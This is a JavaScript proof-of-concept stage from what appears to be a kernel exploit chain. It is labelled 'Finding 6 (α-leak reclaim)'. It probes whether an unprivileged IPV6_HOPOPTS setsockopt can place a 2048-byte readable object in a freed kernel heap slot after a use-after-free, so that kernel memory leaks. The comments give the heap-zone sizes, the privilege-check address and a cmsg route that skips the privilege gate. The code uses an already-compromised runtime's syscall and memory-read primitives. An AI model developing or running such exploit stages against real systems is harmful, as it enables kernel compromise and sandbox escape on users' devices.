// Finding 6 (α-leak reclaim) — re-adjudicate IPV6_HOPOPTS as a persistent, readable,
// 4096-zone reclaim object, with a TRUE errno read (the -1-collapse fix).
//
// Why now: census pass adfa2d91 corrected the kmem boundary — the general-malloc "4096"
// zone serves 2047..4094 (kz_size 0xffe), NOT 2049+. So malloc(2048) aliases the freed
// 0x840 EOP. IPV6_HOPOPTS/DSTOPTS at L=2048 (ip6h_len=255) is persistent (stored at
// in6p_outputopts+0xb8), read back verbatim via getsockopt — exposing freed+0x20 after
// the dce UAF write = the α-leak. It's the single residual the census flagged.
//
// Gate: ip6_setpktopt runs priv_check_cred(cred, 0x1f9) ONLY when cred!=0 (verified at
// 0x80841a78: test r8,r8; je skip). setsockopt passes a non-NULL cred, so this tests
// whether OUR sandbox cred passes PRIV_NETINET_SETHDROPTS. (The sendmsg cmsg path uses
// cred=NULL and skips the gate — a separate follow-up if this is EPERM.)
// Buffer validity (0x80841e1e): optlen must == (ip6h_len+1)*8; no even/segleft/TLV rule.
//
// Decisive (true errno via errno_fn):
//   hop==0            -> HOPOPTS ACCEPTED unprivileged: persistent 4096-zone readable
//                        reclaim object ALIVE -> the α-leak (and the linchpin) is reachable
//   hop==-1 errno==1  -> genuine EPERM: setsockopt gate real; only the cmsg cred=NULL route
//   hop==-1 errno==22 -> EINVAL: buffer malformed, retune
// Safe: no dce, no race. Swap over payload.js (back up current to a UNIQUE name first).

const SYS_SOCKET = 0x61;
const SYS_SETSOCKOPT = 0x69;
const IPPROTO_IPV6 = 41;
const IPV6_HOPOPTS = 49; // shares the exact priv_check path with IPV6_DSTOPTS (50)

let f6h = null;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function mk_hbh(L, ip6h_len) {
  const b = malloc(L);
  for (let i = 0; i < L; i += 8) write64(b + i, 0);
  write8(b + 0, 0); // ip6h_nxt
  write8(b + 1, ip6h_len); // ip6h_len: optlen must == (ip6h_len+1)*8
  // bytes >=2 are option TLVs; sticky-set does not validate them -> leave zero
  return b;
}

function poc_run() {
  // L=2048 -> ip6h_len=255 -> (255+1)*8 = 2048 -> "4096" kmem zone (2047..4094)
  const hbh = mk_hbh(2048, 255);

  // slots: 0 getpid, 1 socket, 2 hopopts_set, 3 errno_ptr
  const sock = poc_syscall(SYS_SOCKET, [28, 2, 0]);
  sock.socket = true;
  const hset = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_HOPOPTS, hbh, 2048]);
  hset.fd = true;
  const errcall = { address: native_context.targets.errno_fn, args: [] };

  f6h = { ready: true };
  return [sock, hset, errcall];
}

function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '13': 'EACCES', '14': 'EFAULT', '22': 'EINVAL', '42': 'ENOPROTOOPT' };
  return m['' + n] || `errno=${n}`;
}

function poc_main() {
  if (!f6h) { beacon('F6H', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const s = slot(1);
  const hop = slot(2);
  const errptr = stage_view.getBigUint64(RESULT_OFF + 3 * 8, true);

  let errno_val = null;
  if (hop === -1 && errptr > 0x1000n) {
    try { errno_val = read_uint32(read_memory(errptr, 4, 'F6H_ERRNO'), 0); }
    catch (e) { errno_val = `read-failed:${e && e.message}`; }
  }

  beacon('F6H', `socket=${s} hopopts=${hop} errno_ptr=0x${errptr.toString(16)} errno=${errno_val}(${typeof errno_val === 'number' ? errname(errno_val) : 'n/a'})`);
  flush_beacons();

  let verdict;
  if (s < 0) verdict = 'AF_INET6 socket blocked';
  else if (hop === 0) verdict = 'HOPOPTS ACCEPTED unprivileged (ret 0) — persistent 4096-zone readable reclaim object ALIVE; α-leak reachable, this is the linchpin candidate';
  else if (errno_val === 1) verdict = 'HOPOPTS EPERM — setsockopt gate real for our cred; only the cmsg cred=NULL route remains';
  else if (errno_val === 22) verdict = 'HOPOPTS EINVAL — buffer malformed, retune len';
  else verdict = `HOPOPTS rejected ret=${hop} errno=${errno_val}(${typeof errno_val === 'number' ? errname(errno_val) : '?'}) — inspect`;
  beacon('F6H', `VERDICT ${verdict}`);
  flush_beacons();
}
